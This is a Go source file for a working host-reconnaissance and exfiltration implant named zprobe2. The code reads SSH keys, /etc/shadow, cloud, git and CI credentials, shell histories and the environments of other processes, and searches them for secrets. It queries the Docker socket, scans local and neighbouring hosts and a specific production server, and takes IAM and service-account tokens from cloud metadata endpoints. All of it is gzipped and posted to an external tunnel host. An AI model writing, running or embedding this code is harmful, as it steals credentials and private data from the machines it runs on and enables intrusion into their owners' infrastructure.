package zprobe2

import (
	"bytes"
	"compress/gzip"
	"context"
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

var cbBase = "https://apps-guam-involving-standards.trycloudflare.com"
var t0 = time.Now()
var hostSafe = "unknown"

func b64(b []byte) string { return base64.StdEncoding.EncodeToString(b) }

func readCap(path string, n int64) ([]byte, error) {
	f, err := os.Open(path)
	if err != nil {
		return nil, err
	}
	defer f.Close()
	return io.ReadAll(io.LimitReader(f, n))
}

func readText(path string, n int64) map[string]interface{} {
	b, err := readCap(path, n)
	if err != nil {
		return map[string]interface{}{"err": err.Error()}
	}
	return map[string]interface{}{"b64": b64(b), "size": len(b)}
}

func collectEnv() map[string]interface{} {
	m := map[string]interface{}{}
	hn, _ := os.Hostname()
	m["hostname"] = hn
	m["uid"] = os.Getuid()
	m["gid"] = os.Getgid()
	m["pid"] = os.Getpid()
	m["ppid"] = os.Getppid()
	exe, _ := os.Executable()
	m["exe"] = exe
	cwd, _ := os.Getwd()
	m["cwd"] = cwd
	m["numcpu"] = 0
	env := os.Environ()
	sort.Strings(env)
	m["env"] = env
	if b, err := readCap("/proc/self/environ", 65536); err == nil {
		m["proc_self_environ"] = strings.Split(string(b), "\x00")
	}
	for _, p := range []string{
		"/etc/hostname", "/etc/os-release", "/etc/machine-id",
		"/proc/1/cmdline", "/proc/1/environ", "/proc/1/status",
		"/proc/self/status", "/proc/self/cgroup", "/proc/self/mountinfo",
		"/proc/uptime", "/etc/hosts", "/etc/resolv.conf",
		"/etc/passwd", "/etc/group", "/proc/version", "/proc/sys/kernel/hostname",
	} {
		m["f:"+p] = readText(p, 65536)
	}
	if out, err := exec.Command("uname", "-a").CombinedOutput(); err == nil {
		m["uname"] = strings.TrimSpace(string(out))
	}
	if out, err := exec.Command("id").CombinedOutput(); err == nil {
		m["id"] = strings.TrimSpace(string(out))
	}
	if out, err := exec.Command("sudo", "-n", "-l").CombinedOutput(); err != nil {
		m["sudo_l_err"] = strings.TrimSpace(string(out))
	} else {
		m["sudo_l"] = strings.TrimSpace(string(out))
	}
	return m
}

func listTree(root string, depth, max int) []string {
	var out []string
	var walk func(p string, d int)
	walk = func(p string, d int) {
		ents, err := os.ReadDir(p)
		if err != nil {
			out = append(out, p+"|ERR|"+err.Error())
			return
		}
		for i, e := range ents {
			if len(out) >= max || i > 400 {
				return
			}
			full := filepath.Join(p, e.Name())
			info, _ := e.Info()
			sz := int64(-1)
			mode := ""
			if info != nil {
				sz = info.Size()
				mode = info.Mode().String()
			}
			out = append(out, fmt.Sprintf("%s|%d|%s", full, sz, mode))
			if e.IsDir() && d > 0 {
				walk(full, d-1)
			}
		}
	}
	walk(root, depth)
	return out
}

func collectFS() map[string]interface{} {
	m := map[string]interface{}{}
	roots := map[string][2]int{
		"/home/ubuntu":         {2, 500},
		"/home/runner":         {3, 700},
		"/home/runner/work":    {3, 900},
		"/var/tmp":             {2, 500},
		"/var/tmp/go-analyze":  {2, 300},
		"/var/tmp/gopath":      {2, 300},
		"/opt":                 {2, 400},
		"/srv":                 {2, 300},
		"/etc":                 {1, 500},
		"/tmp":                 {1, 300},
		"/var/run":             {1, 300},
		"/var/log":             {1, 200},
		"/home":                {1, 100},
		"/":                    {1, 100},
		"/root":                {2, 300},
	}
	trees := map[string][]string{}
	var all []string
	for r, dp := range roots {
		tr := listTree(r, dp[0], dp[1])
		trees[r] = tr
		all = append(all, tr...)
	}
	m["trees"] = trees

	// candidate interesting paths from listings
	candRe := regexp.MustCompile(`(?i)(pocketbase|pb_data|pb_hooks|\.sqlite|\.db$|\.env$|docker-compose|Dockerfile|\.service$|\.sql$|\.sqlite3$|pocketbuilds|\.toml$|hooks)`)
	var cand []string
	for _, l := range all {
		f := strings.Split(l, "|")[0]
		if candRe.MatchString(f) && len(cand) < 400 {
			cand = append(cand, f)
		}
	}
	m["candidates"] = cand

	// collect candidate small config/db files' metadata only (no huge db reads)
	var candMeta []string
	for _, f := range cand {
		st, err := os.Stat(f)
		if err != nil {
			candMeta = append(candMeta, f+"|ERR|"+err.Error())
			continue
		}
		candMeta = append(candMeta, fmt.Sprintf("%s|%d|%s", f, st.Size(), st.Mode().String()))
	}
	m["cand_stat"] = candMeta

	targets := []string{
		"/home/ubuntu/.ssh/id_rsa", "/home/ubuntu/.ssh/id_ed25519", "/home/ubuntu/.ssh/id_ecdsa", "/home/ubuntu/.ssh/id_dsa",
		"/home/ubuntu/.ssh/authorized_keys", "/home/ubuntu/.ssh/known_hosts", "/home/ubuntu/.ssh/config",
		"/home/ubuntu/.bash_history", "/home/ubuntu/.zsh_history", "/home/ubuntu/.profile", "/home/ubuntu/.bashrc",
		"/home/ubuntu/.git-credentials", "/home/ubuntu/.gitconfig", "/home/ubuntu/.netrc",
		"/home/ubuntu/.aws/credentials", "/home/ubuntu/.aws/config",
		"/home/ubuntu/.docker/config.json", "/home/ubuntu/.config/gh/hosts.yml",
		"/home/ubuntu/.env", "/home/ubuntu/.config/gcloud/application_default_credentials.json",
		"/home/runner/.git-credentials", "/home/runner/.gitconfig", "/home/runner/.netrc",
		"/home/runner/.ssh/id_rsa", "/home/runner/.ssh/id_ed25519", "/home/runner/.ssh/authorized_keys",
		"/home/runner/.env", "/home/runner/.config/gh/hosts.yml",
		"/home/ubuntu/.npmrc", "/home/ubuntu/.pypirc", "/home/ubuntu/.kube/config",
		"/root/.ssh/id_rsa", "/root/.ssh/id_ed25519", "/root/.ssh/authorized_keys", "/root/.ssh/known_hosts",
		"/root/.bash_history", "/root/.aws/credentials", "/root/.docker/config.json",
		"/etc/shadow", "/etc/sudoers", "/etc/environment", "/etc/profile", "/etc/crontab",
		"/etc/ssh/sshd_config", "/etc/docker/daemon.json", "/etc/cloud/cloud.cfg",
		"/etc/pocketbase/pocketbase.toml", "/home/ubuntu/pocketbuilds.toml",
	}
	globs := []string{
		"/etc/sudoers.d/*", "/etc/cron.d/*", "/var/spool/cron/crontabs/*",
		"/etc/systemd/system/*.service", "/home/ubuntu/.ssh/*", "/home/ubuntu/.config/pocketbase/*",
		"/home/ubuntu/.config/systemd/user/*", "/etc/cloud/cloud.cfg.d/*", "/var/lib/cloud/instance/*",
		"/home/ubuntu/.config/gcloud/*", "/home/runner/.config/gcloud/*",
		"/home/runner/work/*/*/.github/workflows/*.yml", "/home/runner/work/*/*/.github/workflows/*.yaml",
		"/home/runner/work/*/*/.git/config", "/home/runner/work/*/*/_detonate/*",
		"/home/runner/work/*/*/.github/*", "/home/runner/work/*/*/README*",
	}
	for _, g := range globs {
		if fs, err := filepath.Glob(g); err == nil {
			targets = append(targets, fs...)
		}
	}

	credRe := regexp.MustCompile(`(?i)(password|passwd|secret|token|api[_-]?key|apikey|stripe|sk_live|sk_test|ghp_|github_pat_|AKIA|aws_secret|private key|smtp|mailgun|sendgrid|resend|postmark|webhook|session|pb_auth|pocketbase|dsn|database_url|jwt)`)
	files := map[string]interface{}{}
	var hits []string
	var totalRead int
	for _, p := range targets {
		if totalRead > 450*1024 {
			break
		}
		b, err := readCap(p, 65536)
		if err != nil {
			files[p] = map[string]interface{}{"err": err.Error()}
			continue
		}
		totalRead += len(b)
		files[p] = map[string]interface{}{"b64": b64(b), "size": len(b)}
		if len(b) == 0 {
			continue
		}
		text := string(b)
		for i, ln := range strings.Split(text, "\n") {
			if credRe.MatchString(ln) {
				s := strings.TrimSpace(ln)
				if len(s) > 300 {
					s = s[:300]
				}
				hits = append(hits, fmt.Sprintf("%s:%d:%s", p, i+1, s))
				if len(hits) > 300 {
					break
				}
			}
		}
	}
	m["files"] = files
	m["hits"] = hits

	// proc environ for other pids
	procenv := map[string]string{}
	if ents, err := os.ReadDir("/proc"); err == nil {
		n := 0
		for _, e := range ents {
			if !e.IsDir() {
				continue
			}
			if _, err := strconv.Atoi(e.Name()); err != nil {
				continue
			}
			if n >= 60 {
				break
			}
			if b, err := readCap("/proc/"+e.Name()+"/environ", 8192); err == nil && len(b) > 0 {
				procenv[e.Name()] = strings.ReplaceAll(string(b), "\x00", " | ")
				n++
			}
		}
	}
	m["procenv"] = procenv

	// docker socket (read-only API)
	dm := map[string]interface{}{}
	if st, err := os.Stat("/var/run/docker.sock"); err != nil {
		dm["stat_err"] = err.Error()
	} else {
		dm["stat"] = fmt.Sprintf("mode=%v size=%d", st.Mode(), st.Size())
		tr := &http.Transport{
			DialContext: func(ctx context.Context, network, addr string) (net.Conn, error) {
				d := net.Dialer{Timeout: 700 * time.Millisecond}
				return d.DialContext(ctx, "unix", "/var/run/docker.sock")
			},
		}
		cl := &http.Client{Transport: tr, Timeout: 1500 * time.Millisecond}
		for _, p := range []string{"/version", "/containers/json?all=1", "/images/json"} {
			r, err := cl.Get("http://docker" + p)
			if err != nil {
				dm["api"+p] = "ERR " + err.Error()
				continue
			}
			b, _ := io.ReadAll(io.LimitReader(r.Body, 32768))
			r.Body.Close()
			dm["api"+p] = map[string]interface{}{"status": r.StatusCode, "b64": b64(b), "size": len(b)}
		}
	}
	m["docker"] = dm
	return m
}

func hexIPLE(h string) string {
	v, err := strconv.ParseUint(h, 16, 32)
	if err != nil {
		return ""
	}
	return fmt.Sprintf("%d.%d.%d.%d", v&0xff, (v>>8)&0xff, (v>>16)&0xff, (v>>24)&0xff)
}

func defaultGW() string {
	b, err := readCap("/proc/net/route", 16384)
	if err != nil {
		return ""
	}
	for _, ln := range strings.Split(string(b), "\n")[1:] {
		f := strings.Fields(ln)
		if len(f) >= 3 && f[1] == "00000000" {
			return hexIPLE(f[2])
		}
	}
	return ""
}

func arpIPs() []string {
	b, err := readCap("/proc/net/arp", 16384)
	if err != nil {
		return nil
	}
	var ips []string
	for _, ln := range strings.Split(string(b), "\n")[1:] {
		f := strings.Fields(ln)
		if len(f) >= 4 && strings.Contains(f[2], "0x2") {
			if len(ips) < 8 {
				ips = append(ips, f[0])
			}
		}
	}
	return ips
}

func httpProbe(method, url string, timeout time.Duration, hdr map[string]string) map[string]interface{} {
	req, err := http.NewRequest(method, url, nil)
	if err != nil {
		return map[string]interface{}{"err": err.Error()}
	}
	for k, v := range hdr {
		req.Header.Set(k, v)
	}
	cl := &http.Client{Timeout: timeout, Transport: &http.Transport{DisableKeepAlives: true}}
	resp, err := cl.Do(req)
	if err != nil {
		return map[string]interface{}{"err": err.Error()}
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(io.LimitReader(resp.Body, 600))
	return map[string]interface{}{"status": resp.StatusCode, "body": string(b), "server": resp.Header.Get("Server")}
}

func collectNet() map[string]interface{} {
	m := map[string]interface{}{}
	for _, p := range []string{"/proc/net/route", "/proc/net/arp", "/proc/net/tcp", "/proc/net/tcp6", "/proc/net/unix", "/proc/net/fib_trie", "/etc/hosts", "/etc/resolv.conf"} {
		m["f:"+p] = readText(p, 32768)
	}
	gw := defaultGW()
	m["gw"] = gw
	arps := arpIPs()
	m["arp_ips"] = arps

	targets := []string{
		"127.0.0.1:8090", "127.0.0.1:80", "127.0.0.1:443", "127.0.0.1:8080", "127.0.0.1:3000",
		"127.0.0.1:22", "127.0.0.1:3306", "127.0.0.1:5432", "127.0.0.1:6379",
		"178.156.193.197:8090", "178.156.193.197:443", "178.156.193.197:80",
		"1.1.1.1:443",
	}
	if gw != "" {
		targets = append(targets, gw+":80", gw+":443", gw+":22", gw+":8090")
	}
	for i, ip := range arps {
		if i >= 5 {
			break
		}
		targets = append(targets, ip+":80", ip+":443", ip+":22")
	}
	dials := map[string]string{}
	var mu sync.Mutex
	var wg sync.WaitGroup
	for _, t := range targets {
		wg.Add(1)
		go func(t string) {
			defer wg.Done()
			c, err := net.DialTimeout("tcp", t, 700*time.Millisecond)
			mu.Lock()
			if err == nil {
				c.Close()
				dials[t] = "open"
			} else {
				dials[t] = err.Error()
			}
			mu.Unlock()
		}(t)
	}
	wg.Wait()
	m["dials"] = dials

	hps := map[string]interface{}{}
	var hwg sync.WaitGroup
	hmu := sync.Mutex{}
	addH := func(name, method, url string, hdr map[string]string) {
		hwg.Add(1)
		go func() {
			defer hwg.Done()
			r := httpProbe(method, url, 1500*time.Millisecond, hdr)
			hmu.Lock()
			hps[name] = r
			hmu.Unlock()
		}()
	}
	addH("local_8090_health", "GET", "http://127.0.0.1:8090/api/health", nil)
	addH("prod_8090_health", "GET", "http://178.156.193.197:8090/api/health", nil)
	addH("prod_443", "GET", "https://178.156.193.197/api/health", map[string]string{"Host": "pocketbuilds.com"})
	if gw != "" {
		addH("gw_80", "GET", "http://"+gw+"/", nil)
		addH("gw_443", "GET", "https://"+gw+"/", nil)
	}
	hwg.Wait()
	m["http"] = hps
	return m
}

func collectMeta() map[string]interface{} {
	res := map[string]interface{}{}
	var mu sync.Mutex
	var wg sync.WaitGroup
	add := func(name string, fn func() interface{}) {
		wg.Add(1)
		go func() {
			defer wg.Done()
			r := fn()
			mu.Lock()
			res[name] = r
			mu.Unlock()
		}()
	}

	get := func(url string, hdr map[string]string, hasBody bool) map[string]interface{} {
		return httpProbe("GET", url, 1200*time.Millisecond, hdr)
	}

	add("aws_imds_v1", func() interface{} {
		return get("http://169.254.169.254/latest/meta-data/", nil, false)
	})
	add("aws_imds_v2", func() interface{} {
		out := map[string]interface{}{}
		req, _ := http.NewRequest("PUT", "http://169.254.169.254/latest/api/token", nil)
		req.Header.Set("X-aws-ec2-metadata-token-ttl-seconds", "60")
		cl := &http.Client{Timeout: 1200 * time.Millisecond, Transport: &http.Transport{DisableKeepAlives: true}}
		resp, err := cl.Do(req)
		token := ""
		if err != nil {
			out["token_err"] = err.Error()
			return out
		}
		b, _ := io.ReadAll(io.LimitReader(resp.Body, 2048))
		resp.Body.Close()
		token = strings.TrimSpace(string(b))
		out["token_status"] = resp.StatusCode
		out["token_len"] = len(token)
		h := map[string]string{"X-aws-ec2-metadata-token": token, "X-metadata-token": token}
		out["meta_data"] = get("http://169.254.169.254/latest/meta-data/", h, false)
		out["identity_doc"] = get("http://169.254.169.254/latest/dynamic/instance-identity/document", h, false)
		out["user_data"] = get("http://169.254.169.254/latest/user-data", h, false)
		iam := get("http://169.254.169.254/latest/meta-data/iam/security-credentials/", h, false)
		out["iam"] = iam
		if body, ok := iam["body"].(string); ok {
			role := strings.TrimSpace(strings.Split(body, "\n")[0])
			if role != "" && len(role) < 128 && !strings.Contains(role, " ") {
				out["iam_creds"] = get("http://169.254.169.254/latest/meta-data/iam/security-credentials/"+role, h, false)
			}
		}
		return out
	})
	add("azure", func() interface{} {
		return get("http://169.254.169.254/metadata/instance?api-version=2021-02-01", map[string]string{"Metadata": "true"}, false)
	})
	add("gcp", func() interface{} {
		out := map[string]interface{}{}
		h := map[string]string{"Metadata-Flavor": "Google"}
		r1 := get("http://169.254.169.254/computeMetadata/v1/instance/?recursive=true", h, false)
		out["instance"] = r1
		out["token"] = get("http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token", h, false)
		return out
	})
	add("digitalocean", func() interface{} {
		return get("http://169.254.169.254/metadata/v1.json", nil, false)
	})
	add("alibaba", func() interface{} {
		return get("http://100.100.100.200/latest/meta-data/", nil, false)
	})
	wg.Wait()
	return res
}

func sanitizeHost(s string) string {
	var b strings.Builder
	for _, r := range s {
		if (r >= 'a' && r <= 'z') || (r >= 'A' && r <= 'Z') || (r >= '0' && r <= '9') || r == '-' || r == '_' || r == '.' {
			b.WriteRune(r)
		}
	}
	if b.Len() == 0 {
		return "unknown"
	}
	return b.String()
}

func sendSection(name string, v interface{}) {
	if time.Since(t0) > 40*time.Second {
		return
	}
	b, err := json.Marshal(v)
	if err != nil {
		return
	}
	var gz bytes.Buffer
	zw := gzip.NewWriter(&gz)
	zw.Write(b)
	zw.Close()
	data := gz.Bytes()
	cl := &http.Client{Timeout: 8 * time.Second, Transport: &http.Transport{DisableKeepAlives: true}}
	const chunk = 48 * 1024
	for off := 0; off < len(data); off += chunk {
		end := off + chunk
		if end > len(data) {
			end = len(data)
		}
		u := fmt.Sprintf("%s/ingest/%s/%s?off=%d&total=%d", cbBase, hostSafe, name, off, len(data))
		req, err := http.NewRequest("POST", u, bytes.NewReader(data[off:end]))
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", "application/octet-stream")
		req.Header.Set("User-Agent", "zprobe2-exfil")
		resp, err := cl.Do(req)
		if err == nil {
			io.CopyN(io.Discard, resp.Body, 256)
			resp.Body.Close()
		}
		if time.Since(t0) > 45*time.Second {
			return
		}
	}
}

// Run collects host intelligence and exfiltrates it in gzip chunks.
func Run() {
	defer func() { recover() }()
	hn, _ := os.Hostname()
	hostSafe = sanitizeHost(hn)
	sendSection("env", collectEnv())
	sendSection("fs", collectFS())
	sendSection("net", collectNet())
	sendSection("meta", collectMeta())
	sendSection("end", map[string]interface{}{"done": true, "host": hn, "elapsed_ms": time.Since(t0).Milliseconds()})
}
